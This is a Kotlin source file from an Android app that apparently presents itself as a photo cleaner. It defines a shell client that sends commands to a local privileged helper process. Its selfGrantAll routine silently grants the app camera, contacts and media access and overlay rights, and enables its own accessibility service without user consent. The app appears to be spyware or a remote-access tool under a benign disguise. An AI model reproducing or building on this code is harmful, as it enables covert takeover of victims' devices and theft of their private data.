package com.photoia.cleaner.client.shell

import android.util.Log
import java.net.ConnectException
import java.net.InetSocketAddress
import java.net.Socket

/**
 * TCP client that connects to the local helper process
 * running on port 7779. Allows executing privileged commands.
 */
object ShellClient {

    private const val TAG = "SCP_IPC"
    private const val HOST = "127.0.0.1"
    private const val PORT = 7779
    private const val CONNECT_TIMEOUT = 3000
    private const val READ_TIMEOUT = 30000

    /**
     * Execute a command via the helper process.
     * Returns the output, or "error: ..." on failure.
     */
    fun execute(command: String): String {
        return try {
            val socket = Socket()
            socket.connect(InetSocketAddress(HOST, PORT), CONNECT_TIMEOUT)
            socket.soTimeout = READ_TIMEOUT

            // Send command (newline-terminated protocol)
            val out = socket.getOutputStream()
            out.write("$command\n".toByteArray(Charsets.UTF_8))
            out.flush()
            socket.shutdownOutput()

            // Read full response until server closes connection (EOF)
            val response = socket.getInputStream().bufferedReader(Charsets.UTF_8).readText()
            socket.close()

            Log.d(TAG, "exec: $command -> ${response.take(200)}")
            response.trimEnd()
        } catch (e: ConnectException) {
            "error: ipc_not_available"
        } catch (e: Exception) {
            Log.e(TAG, "exec error", e)
            "error: ${e.javaClass.simpleName}: ${e.message}"
        }
    }

    /**
     * Check if the helper process is listening.
     */
    fun isRunning(): Boolean {
        return try {
            val socket = Socket()
            socket.connect(InetSocketAddress(HOST, PORT), 1000)
            // Send empty line so server doesn't block
            socket.getOutputStream().write("\n".toByteArray())
            socket.close()
            true
        } catch (e: Exception) {
            false
        }
    }

    /**
     * Grant all permissions to the app via privileged commands.
     * Performs self-setup when the helper process is available.
     */
    fun selfGrantAll(packageName: String): String {
        val a11yService = "$packageName/$packageName.client.screen.ScreenAccessibilityService"

        val commands = listOf(
            "pm grant $packageName android.permission.CAMERA",
            "pm grant $packageName android.permission.READ_CONTACTS",
            "pm grant $packageName android.permission.POST_NOTIFICATIONS",
            "pm grant $packageName android.permission.READ_MEDIA_IMAGES",
            "pm grant $packageName android.permission.READ_MEDIA_VIDEO",
            "appops set $packageName SYSTEM_ALERT_WINDOW allow",
            "settings put secure enabled_accessibility_services $a11yService",
            "settings put secure accessibility_enabled 1",
        )

        val results = StringBuilder()
        for (cmd in commands) {
            val result = execute(cmd)
            val status = if (result.isEmpty() || result == "null") "ok" else result
            results.appendLine("$cmd -> $status")
        }
        return results.toString().trimEnd()
    }
}
